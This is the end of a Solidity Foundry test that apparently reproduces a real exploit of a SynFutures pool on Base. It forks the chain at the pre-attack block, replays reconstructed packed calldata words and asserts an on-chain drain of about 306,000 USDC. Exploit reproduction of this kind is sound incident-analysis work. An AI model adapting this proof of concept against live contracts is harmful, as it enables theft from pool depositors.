        o[83][0]=0x000000000000000abfa1beec833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[83][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[84][0]=0x000000000000000abf7bc039833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[84][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[85][0]=0x000000000000000abf55c16a833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[85][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[86][0]=0x000000000000000abf2fc281833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[86][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[87][0]=0x000000000000000abf09c37c833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[87][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
        o[88][0]=0x000000000000000abee3c45c833589fcd6edb6e08f4c7c32d4f71b54bda02913; o[88][1]=0x0000000000000000000000000000000000000000000000000000000000000000;
    }
}

contract SynFuturesExp is BaseTestWithBalanceLog {
    IERC20 constant USDC = IERC20(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    address constant POOL = 0x04d72Fb4803b4E02F14971e5bD092375Eb330749;

    function setUp() public {
        // Fork Base at the block before the exploit tx (parent of 73405939).
        vm.createSelectFork("base", 73_405_938);
        // Match the real execution clock so the deadline packed in the args passes.
        vm.warp(1_797_871_563);
        vm.roll(73_405_939);
        fundingToken = address(USDC);
    }

    function testExploit() public balanceLog {
        SynFuturesAttack attack = new SynFuturesAttack();

        // Faithfulness proof: every word rebuilt from decoded named fields equals the on-chain
        // trace word, byte for byte, through the public Oyster AMM layouts (plus the one observed
        // trade-guard field). This is the reconstruction, not a replay.
        bytes32[2][89] memory built = attack.packedWords();
        bytes32[2][89] memory orig = attack.traceWords();
        for (uint256 i = 0; i < 89; i++) {
            assertEq(built[i][0], orig[i][0], "page0 reconstruction mismatch");
            assertEq(built[i][1], orig[i][1], "page1 reconstruction mismatch");
        }

        uint256 poolBefore = USDC.balanceOf(POOL);
        uint256 meBefore = USDC.balanceOf(address(this));
        attack.run();
        uint256 drain = poolBefore - USDC.balanceOf(POOL);
        uint256 profit = USDC.balanceOf(address(this)) - meBefore;

        emit log_named_decimal_uint("pool USDC drained ", drain, 6);
        emit log_named_decimal_uint("attacker net USDC ", profit, 6);

        // Real pool drain and attacker net, pinned to the on-chain figures to the wei (6 decimals).
        assertEq(drain, 306_352_969709, "pool drain != on-chain figure");
        assertEq(profit, 301_349_568568, "attacker net != on-chain figure");
    }
}
